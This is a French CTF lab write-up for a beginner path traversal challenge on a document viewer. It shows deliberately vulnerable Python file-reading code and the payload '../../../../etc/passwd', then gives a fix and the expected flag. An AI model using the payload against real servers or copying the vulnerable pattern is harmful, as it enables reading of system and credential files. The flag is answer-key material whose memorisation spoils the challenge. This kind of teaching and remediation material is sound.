# Défi CTF : Path Traversal & Arbitrary File Read

* **Catégorie** : Web - Server-Side
* **Difficulté** : Débutant (1 / 5)
* **Points** : 15 pts
* **Image Docker** : `ctf/web-lfi-traversal:1.0`
* **Flag attendu** : `CTF{d1r3ct0ry_tr4v3rs4l_3tc_p4sswd}`

---

## 1. Contexte du Défi
Le portail `UPJV DocViewer` offre un catalogue de documents téléchargeables et consultables en ligne (règlement intérieur, guides pédagogiques...).
L'utilisateur transmet le nom du fichier à visualiser via le paramètre GET `file`.

## 2. Vulnérabilité
L'application résout le chemin du fichier demandé en utilisant `os.path.join` sans vérifier si le chemin canonique résultant reste confiné au répertoire `documents/` :
```python
target_path = os.path.join(DOCS_DIR, filename)
with open(target_path, "r") as f:
    content = f.read()
```

Un attaquant peut injecter des séquences de remontée d'arborescence (`../`) pour lire n'importe quel fichier sur le système d'exploitation du serveur.

## 3. Méthodologie d'Exploitation
1. Découverte du paramètre vulnérable : `/api/view?file=guide_s5.txt`.
2. Injection de la séquence de traversée pour lire `/etc/passwd` :
   ```
   /api/view?file=../../../../etc/passwd
   ```
3. Le flag se trouve dans le champ GECOS de l'utilisateur `ctf_admin`, ou directement dans `/flag.txt`.
4. Exécution du script automatisé `solution.py` :
   ```bash
   python solution.py http://localhost:80
   ```

## 4. Remédiation
- Valider le nom de fichier avec une liste blanche ou `os.path.basename(filename)`.
- Vérifier que le chemin canonique absolu appartient bien au répertoire autorisé :
  ```python
  safe_path = os.path.abspath(os.path.join(DOCS_DIR, filename))
  if not safe_path.startswith(os.path.abspath(DOCS_DIR)):
      return jsonify({"error": "Accès interdit."}), 403
  ```
